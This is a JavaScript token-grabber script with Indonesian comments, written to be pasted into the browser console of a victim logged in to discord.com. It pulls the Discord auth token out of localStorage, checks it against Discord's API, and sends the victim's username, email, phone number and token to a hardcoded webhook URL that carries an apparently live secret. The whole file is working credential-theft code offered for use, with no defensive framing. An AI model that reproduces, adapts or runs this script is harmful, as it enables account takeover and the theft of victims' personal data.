// grab-mobile.js — Discord Web Token Grabber (Mobile Console)
// Target: Browser console (Chrome Android / Safari iOS with Web Inspector)
// Note: Harus dijalanin pas korban lagi login di discord.com

(async () => {
    const WEBHOOK_URL = "https://discord.com/api/webhooks/1575822840941510716/tRPeLVuMsCXewp8d9W9N_5_UPOc_N4htUrC8eYXGZVA2JNXox0ed9dS88rZIn2E2cXx9"; // GANTI PAKE WEBHOOK LO

    // 1. Ambil semua localStorage
    let token = null;
    
    // Cara 1: Cari key persis 'token' atau yang mirip
    for (let i = 0; i < localStorage.length; i++) {
        const key = localStorage.key(i);
        if (key === "token" || key.startsWith("token_")) {
            token = localStorage.getItem(key);
            break;
        }
    }

    // Cara 2: Fallback, regex scan semua value di localStorage
    if (!token) {
        for (let i = 0; i < localStorage.length; i++) {
            const val = localStorage.getItem(localStorage.key(i));
            if (typeof val === "string") {
                // Regex token Discord (3 bagian dipisah titik)
                const match = val.match(/[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}/);
                if (match) {
                    token = match[0];
                    break;
                }
            }
        }
    }

    // 2. Kalo dapet, validasi ke API Discord & kirim
    if (token) {
        try {
            // Validasi token
            const userRes = await fetch("https://discord.com/api/v10/users/@me", {
                headers: { "Authorization": token }
            });
            const user = await userRes.json();
            
            if (user.id) {
                // Kirim ke Webhook
                await fetch(WEBHOOK_URL, {
                    method: "POST",
                    headers: { "Content-Type": "application/json" },
                    body: JSON.stringify({
                        username: "Mobile Web Grabber",
                        embeds: [{
                            title: "📱 Token Captured (Mobile Web)",
                            color: 65280, // Green
                            fields: [
                                { name: "Username", value: `${user.username}#${user.discriminator}`, inline: true },
                                { name: "Email", value: user.email || "N/A", inline: true },
                                { name: "Phone", value: user.phone || "N/A", inline: true },
                                { name: "Token", value: `\`${token}\``, inline: false }
                            ],
                            footer: { text: "Mobile Grabber by N" }
                        }]
                    })
                });
                console.log("✅ Token sent to webhook.");
            } else {
                console.log("❌ Token invalid / expired.");
            }
        } catch (e) {
            console.error("Error:", e);
        }
    } else {
        console.log("❌ Token not found in localStorage.");
    }
})();
